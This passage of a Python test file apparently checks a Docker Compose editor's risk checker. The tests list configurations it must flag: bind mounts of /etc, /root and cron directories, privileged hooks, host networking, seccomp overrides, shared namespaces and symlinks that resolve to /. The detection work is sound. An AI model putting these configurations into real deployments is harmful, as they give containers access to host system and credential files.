        ({"volumes": {"v": {"name": "shop_v", "driver_opts": {"type": "none", "o": "bind", "device": "/opt"}}}}, "/opt"),
        ({"volumes": {"v": {"name": "shop_v", "driver_opts": {"type": "ext4", "device": "/srv/disk.img"}}}}, "ext4"),
        ({"volumes": {"v": {"name": "shop_v", "driver_opts": {"type": "nfs", "o": "bind", "device": "/etc"}}}}, "/etc"),
        ({"volumes": {"v": {"name": "shop_v", "driver_opts": {"type": "tmpfs", "o": "bind", "device": "/root"}}}}, "/root"),
        ({"volumes": {"v": {"name": "shop_v", "driver_opts": {"type": "cifs", "o": "rw,bind", "device": "/home/nico"}}}}, "/home/nico"),
        ({"volumes": {"v": {"name": "fremd_v"}}}, "„fremd_v“"),
        ({"volumes": {"v": {"name": "shop_v", "driver": "irgendwas"}}}, "„irgendwas“"),
        ({"networks": {"n": {"name": "host"}}}, "host"),
        ({"networks": {"n": {"name": "shop_n", "driver": "macvlan"}}}, "macvlan"),
        ({"networks": {"n": {"name": "vorhanden", "external": True}}}, "external"),
        ({"services": {"a": {"security_opt": ["seccomp=/tmp/profil.json"]}}}, "seccomp=/tmp/profil.json"),
        ({"services": {"a": {"security_opt": ["label=type:spc_t"]}}}, "label=type:spc_t"),
        ({"services": {"a": {"network_mode": "container:fremd"}}}, "network_mode: container:fremd"),
        ({"services": {"a": {"pid": "service:b"}}}, "pid: service:b"),
        ({"services": {"a": {"ipc": "container:x"}}}, "ipc: container:x"),
        ({"services": {"a": {"post_start": [{"command": "id", "privileged": True}]}}}, "privileged"),
        ({"services": {"a": {"pre_stop": [{"command": "id", "privileged": True}]}}}, "privileged"),
        ({"services": {"a": {"volumes": [{"type": "bind", "source": "/var/spool/cron"}]}}}, "/var/spool/cron"),
        ({"services": {"a": {"volumes": [{"type": "bind", "source": "/home", "read_only": True}]}}}, "/home"),
        ({"services": {"a": {"volumes": [{"type": "bind", "source": "/var/backups", "read_only": True}]}}}, "/var/backups"),
        ({"services": {"a": {"volumes": [{"type": "bind", "source": "/var/lib/systemd"}]}}}, "/var/lib/systemd"),
        ({"secrets": {"s": {"name": "shop_s", "file": "/home/nico/geheim"}}}, "/home/nico/geheim"),
    ],
)
def test_what_is_not_known_harmless_is_risky(config, needle):
    lines = _warn(config)
    assert lines and any(needle in line for line in lines), lines


def test_a_link_inside_a_data_folder_is_judged_by_its_target():
    link = f"{FOLDER}/daten/root"
    config = {"services": {"a": {"volumes": [{"type": "bind", "source": link}]}}}
    assert _warn(config) == []
    assert _warn(config, resolved={link: f"{FOLDER}/daten/echt"}) == []
    assert _warn(config, resolved={link: "/"}) == ["„a“ bindet / vom Server ein."]
    assert _warn(config, resolved={link: "/home/nico"}) == [f"„a“ bindet {link}, das auf dem Server auf /home/nico zeigt, außerhalb der Datenordner."]


@pytest.mark.asyncio
async def test_the_check_resolves_links_on_the_server(tmp_path):
    env = _setup(tmp_path)
    await env.store.add("h1", _stack())
    config = {"name": "shop", "services": {"web": {"image": "x", "volumes": [{"type": "bind", "source": f"{FOLDER}/daten/root"}]}}}
    env.fake.config = result(json.dumps(config))
    host = SimpleNamespace(id="h1")
    calm = await env.editor.check(host, _stack(), 0, NEW)
    assert calm.warnings == ()
    env.fake.real_paths[f"{FOLDER}/daten/root"] = "/"
    tricked = await env.editor.check(host, _stack(), 0, NEW)
    assert tricked.warnings, "ein Verweis auf / ist riskant"
    assert ["realpath", "-m", "--", f"{FOLDER}/daten/root"] in env.fake.argv_calls


@pytest.mark.asyncio
async def test_unresolvable_links_are_a_warning_not_a_pass(tmp_path):
    env = _setup(tmp_path)
    config = {"name": "shop", "services": {"web": {"image": "x", "volumes": [{"type": "bind", "source": f"{FOLDER}/daten"}]}}}
    env.fake.config = result(json.dumps(config))
    original = env.fake.run_argv

    async def run_argv(host, argv, **kwargs):
        if argv[:1] == ["realpath"]:
            return result(stderr="realpath: invalid option -- 'm'\n", code=1)
        return await original(host, argv, **kwargs)

    env.fake.run_argv = run_argv
    checked = await env.editor.check(SimpleNamespace(id="h1"), _stack(), 0, NEW)
    assert len(checked.warnings) == 1 and f"{FOLDER}/daten" in checked.warnings[0]


@pytest.mark.asyncio
async def test_an_unexpected_error_while_resolving_is_a_warning(tmp_path):
    env = _setup(tmp_path)
    config = {"name": "shop", "services": {"web": {"image": "x", "volumes": [{"type": "bind", "source": f"{FOLDER}/daten"}]}}}
    env.fake.config = result(json.dumps(config))
    original = env.fake.run_argv

    async def run_argv(host, argv, **kwargs):
        if argv[:1] == ["realpath"]:
            raise RuntimeError("Kanal kaputt")
        return await original(host, argv, **kwargs)

    env.fake.run_argv = run_argv
    checked = await env.editor.check(SimpleNamespace(id="h1"), _stack(), 0, NEW)
    assert len(checked.warnings) == 1 and f"{FOLDER}/daten" in checked.warnings[0]


def test_a_service_of_the_same_file_may_share_the_network():
    own = {"services": {"vpn": {"image": "x"}, "app": {"image": "x", "network_mode": "service:vpn", "pid": "service:vpn"}}}
    assert _warn(own) == []
    other = {"services": {"app": {"image": "x", "network_mode": "service:fehlt"}}}
    assert any("network_mode: service:fehlt" in line for line in _warn(other))


def test_a_build_context_in_the_stack_folder_is_calm_and_is_resolved():
    _, editor, _, _ = _mods()
    config = {"name": "shop", "services": {"a": {"build": {"context": FOLDER, "dockerfile": "Dockerfile"}}}}
    assert _warn(config) == []
    assert editor.bind_sources(config, (FOLDER,)) == [FOLDER]
    assert _warn(config, resolved={FOLDER: "/home/deck"}) != []
